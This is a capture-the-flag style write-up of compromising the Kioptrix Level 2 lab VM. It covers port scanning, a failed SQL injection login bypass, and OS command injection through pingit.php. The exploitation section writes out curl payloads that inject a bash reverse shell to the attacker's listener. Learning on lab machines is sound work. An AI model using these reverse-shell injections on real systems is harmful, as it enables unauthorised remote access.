# Kioptrix Level 2 — Exploitation Writeup

**Target:** Kioptrix Level 2 (VulnHub) — `10.0.2.5`
**Attacker:** Kali Linux — `10.0.2.15`

This one didn't go exactly to plan. The documented approach for this box starts with a SQL injection login bypass — in my run, that step didn't produce the expected result in the browser, so I had to find and use the real underlying vulnerability directly instead: OS command injection in a post-login network diagnostics tool.

---

## Phase 1 — Reconnaissance

```bash
netdiscover -r 10.0.2.0/24
ping -c 4 10.0.2.5
nmap -sV -sC -p 1-1000 10.0.2.5
nmap -sS -p 1-1000 10.0.2.5
```

Found a web application on port 80, including a login page that documented walkthroughs of this box typically bypass with a SQL injection payload (e.g. `' or 1=1 --`).

## Phase 2 — The SQLi bypass didn't work as expected

I tried the standard SQL injection login bypass in the browser. It didn't produce the expected admin redirect — no visible change on the page. Rather than keep fighting the login form blind, I went looking for the actual vulnerable component directly.

I also checked `searchsploit CUPS 1.1` as a possible alternate vector on this box — that was a dead end, not the real issue.

## Phase 3 — Finding and exploiting the real vulnerability: command injection

The box has a network diagnostics page (`pingit.php`) that takes an IP address and pings it — and passes that input straight to a shell command without sanitization.

```bash
nc -lvnp 4444
```

First attempt — pointed the reverse shell at the wrong host (the target's own IP instead of my attacker IP), so nothing came back:

```bash
curl -X POST http://10.0.2.5/pingit.php \
  --data "ip=127.0.0.1; bash -i >& /dev/tcp/10.0.2.5/4444 0>&1&submit=submit"
```

Fixed the `LHOST` typo, but still using plain `--data`, which doesn't URL-encode the payload — special characters like `;` and `&` can get mangled or split incorrectly before reaching the target:

```bash
curl -X POST http://10.0.2.5/pingit.php \
  --data "ip=127.0.0.1; bash -i >& /dev/tcp/10.0.2.15/4444 0>&1&submit=submit"
```

Final, working version — switched to `--data-urlencode` so the semicolon and ampersand in the payload survive intact as part of the `ip` field instead of being interpreted by curl/HTTP as separate form fields:

```bash
curl -X POST http://10.0.2.5/pingit.php \
  --data-urlencode "ip=127.0.0.1; bash -i >& /dev/tcp/10.0.2.15/4444 0>&1" \
  --data-urlencode "submit=submit"
```

**Result:** reverse shell received on the `nc` listener, as the web server's low-privilege user.

## Where I stopped

I had a working shell but not root. This box's actual privilege escalation path requires kernel exploit knowledge I hadn't studied yet at the time, so I stopped here rather than guess. Revisiting this with proper privesc technique is on the list.

---

## Takeaways

- A documented walkthrough doesn't always reproduce exactly — this VM's SQLi login bypass didn't behave as described, and the right move was to look for the actual vulnerable endpoint instead of forcing the documented step to work.
- `curl --data` vs `--data-urlencode` matters when your payload contains shell metacharacters (`;`, `&`) — plain `--data` can let them get mangled or split the form body incorrectly; `--data-urlencode` keeps the payload intact as a single field value.
- Getting a shell isn't the finish line. I'm documenting the stopping point honestly instead of claiming a full compromise I didn't achieve.
